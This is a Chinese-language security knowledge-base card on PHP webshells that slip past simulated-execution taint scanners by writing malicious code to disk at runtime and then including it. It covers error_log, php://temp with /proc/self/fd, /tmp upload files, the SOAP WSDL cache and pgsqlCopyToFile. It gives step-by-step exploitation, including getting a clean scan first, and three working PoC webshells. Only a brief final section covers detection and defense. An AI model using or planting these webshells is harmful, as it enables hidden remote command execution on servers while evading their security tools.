---
id: web-php-rce-webshell-simulated-taint-write-then-include
title: PHP WebShell 绕过模拟污点引擎：引擎不建模文件写入，先写后含拼出完整后门
type: scenario
domain: web
path: web/php/rce
technique: simulated-taint-engine-write-then-include
tags:
- php
- webshell
- evasion
- taint-analysis
- simulated-execution
- write-then-include
- error-log
- php-temp
- soap
- pdo-pgsql
- spl
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1028
  verified_at: '2026-12-10T06:33:19+08:00'
  notes: 已对照原文核对：error_log 写日志后 include、php://temp/maxmemory:1 溢写经 /proc/self/fd 包含、RecursiveDirectoryIterator 遍历 /tmp 的 php 前缀上传临时文件、SoapClient WSDL 磁盘缓存 wsdl-<user>-<ver><md5> 包含、pgsqlCopyToFile 导出 CSV 后包含，五种写入口与原文逐一对应（原文均标注判白）；与 error_log 直写 Web 目录卡（直接访问日志）机制不同，独立成立。未在伏魔环境复测。
url: /docs/web/php/rce/web-php-rce-webshell-simulated-taint-write-then-include/
draft: false
kb_aliases:
- error_log 写文件包含免杀
- php://temp 配合 /proc/self/fd 包含
- RecursiveDirectoryIterator 包含上传临时文件
- SoapClient WSDL 缓存包含
- pgsqlCopyToFile 写文件包含
- 模拟污点引擎写文件绕过
---

## 一句话结论

模拟污点引擎只对 AST 中的变量与函数调用做求值模拟，无法真实执行文件写入，也无法知道运行时落盘内容；因此"写文件 + 包含"两步可以把真正的恶意代码移出被检测文件的静态内容——文件本身只包含无害的写操作（`error_log`、`php://temp`、`pgsqlCopyToFile`、SOAP WSDL 缓存、上传临时文件遍历）和一次 `include`，引擎模拟时看不到后门内容，真实 PHP 执行时写出的内容被包含并执行，升级为完整 WebShell。

## 原理

- 污点模拟引擎（如阿里云伏魔）在解释 AST 时可以精确求值字符串、拼接和部分内置函数，但它不真正落盘、也不真正读盘：`error_log()` 写入的内容、`fopen('php://temp')` 溢写到磁盘的临时文件、PDO 导出到 CSV 的数据库数据，都不在它的"变量世界"里。
- 因此文件名/内容可控的写操作 + `include` 组合，等价于把"危险代码"推迟到运行时由真实 PHP 生成：检测时文件里没有 `system`/`eval` 字面量与危险调用链，真实执行时 include 进来的内容才是后门。
- 常见写入口（文中逐一验证判白）：
  - **error_log**：`ini_set('log_errors','On'); ini_set('error_log','test.log'); error_log($_GET['a']); include 'test.log';`——请求参数原样写进日志文件再包含，日志内容即 PHP 代码。
  - **php://temp + /proc/self/fd**：`fopen("php://temp/maxmemory:1","r+")` 让超过 1 字节的流自动落盘；写入 `<?php session_start();$a='system';?>` 与 `<?php $b=session_id();?>` 后，`include "/proc/self/fd/<fd>"` 把临时文件当 PHP 执行，`$a($b)` 即 `system(session_id())`；引擎无法沿文件描述符取回写入内容。
  - **RecursiveDirectoryIterator**：遍历 `/tmp`，把文件名以 `php` 开头的文件全部 `include_once`——PHP 处理上传请求时临时文件名默认以 `php` 开头且内容就是上传文件本体，等于"包含任意上传内容"，起到通配符效果；SPL 迭代器不属于引擎的敏感 sink。
  - **SoapClient WSDL 磁盘缓存**：`ini_set("soap.wsdl_cache_dir","./")` + `WSDL_CACHE_DISK`，把含 `<?=system(session_id(session_start()));?>` 的 URL 作为 WSDL 地址；缓存文件名可由 `md5($target)`、用户名与 wsdl 版本前缀精确预测（`wsdl-<user>-<ver><md5>`），随后 `include` 该缓存文件执行 URL 中的代码。
  - **pgsqlCopyToFile**：PDO 的 `pgsqlCopyToFile` 把数据库表导出为 CSV，表中一行数据为 `<?php phpinfo();?>`，导出文件 `include` 后即执行——写文件能力由数据库扩展提供，不在文件系统函数的黑名单内。
- **为什么成立**：检测引擎的"精确求值"边界止于其模拟的函数模型；任何"内容由运行时环境（日志、临时流、数据库、远端 WSDL）产生"的写入都无法被静态模拟，包含后又回到真实 PHP 解析器执行。攻击者用一层写操作把恶意内容与检测文件解耦，等价于文中"升级为一个完整的 webshell"。

## 触发条件

- 目标使用模拟执行型 WebShell 检测，且被检文件允许包含运行时生成的文件（include 未被禁）。
- 对应写入口可用：`error_log` 可写且路径可控（或在 Web 目录）；`php://temp`/`/proc/self/fd` 可访问；`/tmp` 有 PHP 上传临时文件；`soap` 扩展存在且缓存目录可写；`pdo_pgsql` 可用且能连数据库。
- 真实 PHP 执行环境与检测器分离（检测器不落地文件）。
- 攻击者可控制请求参数/上传内容以注入待执行代码。

## 利用步骤

1. 确认检测形态为"模拟求值"，先用 `include` 一个不存在文件的无害样本观察是否被判白。
2. 按环境选写入口：最通用是 `error_log($_GET['a'])` + `include 'test.log'`；其次为 `php://temp` + `/proc/self/fd`（需枚举实际 fd 号）。
3. 文件内不出现任何敏感函数：只有写操作与 include；恶意代码放在请求参数、上传文件、数据库行或 WSDL URL 中。
4. 提交扫描确认安全；再发真实请求写入 payload 并触发 include，验证命令执行回显。
5. 需要稳定复用时，先用无害内容探测写路径（日志文件是否可写、fd 是否可包含），再切换为恶意内容。

## PoC

```php
<?php
// 写日志再包含
ini_set('log_errors', 'On');
ini_set('error_log', 'test.log');
error_log($_GET['a']);
include 'test.log';
```

```php
<?php
// php://temp 溢写落盘，经 /proc/self/fd 包含后执行 system(session_id())
$tempStream = fopen("php://temp/maxmemory:1", "r+");
fwrite($tempStream, "<?php session_start();\$a = 'system';?>\n");
fwrite($tempStream, "<?php \$b = session_id();?>\n");
rewind($tempStream);
include "/proc/self/fd/5"; // fd 号需按实际环境枚举
$a($b);
fclose($tempStream);
```

```php
<?php
// 遍历 /tmp 包含上传临时文件（phpXXXXXX）
$it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator("/tmp"));
foreach ($it as $file) {
    if ($file->isFile() && strpos($file->getFilename(), 'php') === 0) {
        include_once $file->getPathname();
    }
}
```

## 变体与关联

- 写入口变体：`error_log` 的路径/内容可控；`syslog()`、`session` 文件（`sess_` 前缀被检测时可用其他落盘方式）；数据库导出（`pgsqlCopyToFile`、`INTO OUTFILE`）；模板/缓存目录写入。
- 包含入口变体：`/proc/self/fd/N` 也可用于包含已打开的上传临时文件或日志句柄；`RecursiveDirectoryIterator` 换成 `glob('/tmp/php*')`、`DirectoryIterator`。
- 关联：错误日志投毒直接写 Web 目录拿 shell 见 [[web-php-file-inclusion-php-error-log-poisoning-webshell]]（该卡是写进 Web 目录直接访问，本卡是写后 `include` 并针对模拟引擎）；`/proc/self/fd` 读取已打开文件见 [[web-php-file-inclusion-proc-self-fd-open-handle-read]]；`.user.ini` 写入实现自动包含见 [[web-php-file-inclusion-user-ini-auto-prepend-rce]]。
- 局限：需要真实可用的写入口与扩展；`/proc/self/fd` 在部分环境不可用；检测器若对 include 目标做动态跟踪或运行时 RASP 存在，仍可能被发现。

## 检测与防御

- 检测：文件同时出现 `error_log`/`php://temp`/`RecursiveDirectoryIterator`/`SoapClient`/`pgsqlCopyToFile` 等写操作与 `include`；`ini_set('error_log', ...)`、`ini_set('soap.wsdl_cache_dir', ...)` 指向 Web 目录；进程运行时 include 了日志/临时/缓存文件。
- 防御：检测器对"写后含"模式增加规则（写操作 + include 组合）；`open_basedir` 限制包含范围；日志与缓存目录不可被 PHP 用户写入或不可被 include（`open_basedir`/`include_path` 白名单）；关闭不必要扩展；运行时监控 `include` 的目标来源。
